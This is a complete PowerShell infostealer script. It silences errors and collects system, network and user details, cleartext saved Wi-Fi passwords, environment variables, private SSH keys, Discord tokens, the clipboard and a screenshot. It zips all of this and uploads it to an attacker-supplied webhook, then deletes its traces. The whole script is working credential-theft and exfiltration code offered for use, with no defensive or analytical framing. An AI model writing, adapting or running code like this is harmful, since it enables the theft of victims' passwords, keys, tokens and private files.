param([string]$Hook)
if (-not $Hook) { exit 1 }

$ProgressPreference = 'SilentlyContinue'
$ErrorActionPreference = 'SilentlyContinue'
$Tag = "$env:COMPUTERNAME-$env:USERNAME"
$out = Join-Path $env:TEMP ("dmp_" + [guid]::NewGuid().ToString("N").Substring(0,8))
New-Item -ItemType Directory -Path $out -Force | Out-Null
$R = Join-Path $out "report.txt"
function L($t) { Add-Content -Path $R -Value $t -Encoding UTF8 }

L "Captured: $(Get-Date -Format u) | Host: $Tag"

L "`n=== SYSTEM ==="
$os = Get-CimInstance Win32_OperatingSystem
$cs = Get-CimInstance Win32_ComputerSystem
L "OS: $($os.Caption) $($os.Version) build $($os.BuildNumber)"
L "Uptime: $((Get-Date) - $os.LastBootUpTime)"
L "Arch: $env:PROCESSOR_ARCHITECTURE | Model: $($cs.Manufacturer) $($cs.Model)"
L "Serial: $((Get-CimInstance Win32_BIOS).SerialNumber) | Domain: $($cs.Domain)"
L "Admin: $(([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator))"

L "`n=== NETWORK ==="
try { L "Public IP: $((Invoke-RestMethod 'https://api.ipify.org?format=json' -TimeoutSec 10).ip)" } catch {}
try { L "Geo: $((Invoke-RestMethod 'http://ip-api.com/json/' -TimeoutSec 10) | ConvertTo-Json -Compress)" } catch {}
Get-NetIPConfiguration | ForEach-Object {
  L "Adapter $($_.InterfaceAlias) | IP $($_.IPv4Address.IPAddress) | GW $($_.IPv4DefaultGateway.NextHop) | DNS $($_.DNSServer.ServerAddresses -join ',')"
}
Get-NetAdapter | ForEach-Object { L "MAC $($_.Name): $($_.MacAddress) [$($_.Status)]" }

L "`n=== WIFI (current) ==="
(netsh wlan show interfaces) | Select-String "SSID|BSSID|Signal|Authentication|Cipher" | ForEach-Object { L $_.Line.Trim() }

L "`n=== WIFI (saved profiles, cleartext) ==="
$profiles = (netsh wlan show profiles) | Select-String "All User Profile" | ForEach-Object { ($_ -split ':',2)[1].Trim() }
foreach ($p in $profiles) {
  $d = netsh wlan show profile name="$p" key=clear
  $k = ($d | Select-String "Key Content" | ForEach-Object { ($_ -split ':',2)[1].Trim() }) -join ''
  $a = ($d | Select-String "Authentication" | Select-Object -First 1 | ForEach-Object { ($_ -split ':',2)[1].Trim() })
  L "SSID: $p | Auth: $a | PSK: $k"
}
New-Item -ItemType Directory "$out\wifi" -Force | Out-Null
netsh wlan export profile key=clear folder="$out\wifi" | Out-Null

L "`n=== USERS ==="
Get-LocalUser | ForEach-Object { L "$($_.Name) enabled=$($_.Enabled) lastlogon=$($_.LastLogon)" }
L "--- Administrators ---"
Get-LocalGroupMember -Group "Administrators" | ForEach-Object { L "$($_.Name) [$($_.ObjectClass)]" }

L "`n=== AV / DEFENDER ==="
(Get-CimInstance -Namespace root/SecurityCenter2 -ClassName AntiVirusProduct).displayName | ForEach-Object { L $_ }
L (Get-MpComputerStatus | Select-Object AMServiceEnabled,RealTimeProtectionEnabled,AntivirusSignatureVersion | Format-List | Out-String)

L "`n=== ENV ==="
Get-ChildItem Env: | ForEach-Object { L "$($_.Name)=$($_.Value)" }

L "`n=== PROCESSES (top 60 by RAM) ==="
L (Get-Process | Sort-Object WS -Desc | Select-Object -First 60 Name,Id,WS | Format-Table -AutoSize | Out-String)

L "`n=== LISTENING PORTS ==="
L (Get-NetTCPConnection -State Listen | Select-Object LocalAddress,LocalPort,OwningProcess | Sort-Object LocalPort | Format-Table -AutoSize | Out-String)

L "`n=== INSTALLED SOFTWARE ==="
Get-ItemProperty "HKLM:\Software\Microsoft\Windows\CurrentVersion\Uninstall\*","HKLM:\Software\Wow6432Node\Microsoft\Windows\CurrentVersion\Uninstall\*" |
  Where-Object DisplayName | ForEach-Object { L "$($_.DisplayName) $($_.DisplayVersion)" }

L "`n=== RECENT FILES ==="
Get-ChildItem "$env:APPDATA\Microsoft\Windows\Recent" | Sort-Object LastWriteTime -Desc |
  Select-Object -First 40 | ForEach-Object { L "$($_.LastWriteTime) $($_.Name)" }

L "`n=== DESKTOP / DOWNLOADS / DOCUMENTS ==="
"Desktop","Downloads","Documents" | ForEach-Object {
  $d = [Environment]::GetFolderPath($_)
  L "-- $_ --"
  Get-ChildItem $d | ForEach-Object { L $_.Name }
}

L "`n=== SSH KEYS ==="
if (Test-Path "$env:USERPROFILE\.ssh") {
  Get-ChildItem "$env:USERPROFILE\.ssh" | ForEach-Object { L $_.Name }
  Get-ChildItem "$env:USERPROFILE\.ssh\id_*" -Exclude "*.pub" | ForEach-Object {
    L "--- $($_.Name) ---"; L (Get-Content $_.FullName -Raw)
  }
}

L "`n=== DISCORD TOKENS (heuristic) ==="
Get-ChildItem "$env:APPDATA\discord\Local Storage\leveldb\*.ldb" | ForEach-Object {
  Select-String -Path $_.FullName -Pattern '[\w-]{24,26}\.[\w-]{6}\.[\w-]{25,110}' -AllMatches |
    ForEach-Object { $_.Matches.Value } | Select-Object -Unique | ForEach-Object { L $_ }
}

L "`n=== CLIPBOARD ==="
try { L (Get-Clipboard -Raw) } catch {}

try {
  Add-Type -AssemblyName System.Windows.Forms,System.Drawing
  $b = [System.Windows.Forms.SystemInformation]::VirtualScreen
  $bmp = New-Object System.Drawing.Bitmap $b.Width, $b.Height
  $g = [System.Drawing.Graphics]::FromImage($bmp)
  $g.CopyFromScreen($b.Left, $b.Top, 0, 0, $bmp.Size)
  $bmp.Save("$out\screen.png", [System.Drawing.Imaging.ImageFormat]::Png)
  $g.Dispose(); $bmp.Dispose()
} catch {}

$zip = Join-Path $env:TEMP ("dump_$Tag.zip")
Compress-Archive -Path "$out\*" -DestinationPath $zip -Force

Add-Type -AssemblyName System.Net.Http
$ok = $false
for ($i = 1; $i -le 3 -and -not $ok; $i++) {
  try {
    $client = New-Object System.Net.Http.HttpClient
    $client.Timeout = [TimeSpan]::FromSeconds(90)
    $mp = New-Object System.Net.Http.MultipartFormDataContent
    $bytes = [System.IO.File]::ReadAllBytes($zip)
    $bc = New-Object System.Net.Http.ByteArrayContent($bytes, 0, $bytes.Length)
    $bc.Headers.ContentType = [System.Net.Http.Headers.MediaTypeHeaderValue]::Parse("application/zip")
    $mp.Add($bc, "file", "dump_$Tag.zip")
    $json = @{ content = "**$Tag** | $((Get-Date).ToString('u'))" } | ConvertTo-Json -Compress
    $mp.Add((New-Object System.Net.Http.StringContent($json)), "payload_json")
    $resp = $client.PostAsync($Hook, $mp).GetAwaiter().GetResult()
    $ok = $resp.IsSuccessStatusCode
    $client.Dispose()
  } catch { Start-Sleep 3 }
}
Remove-Item $out -Recurse -Force
Remove-Item $zip -Force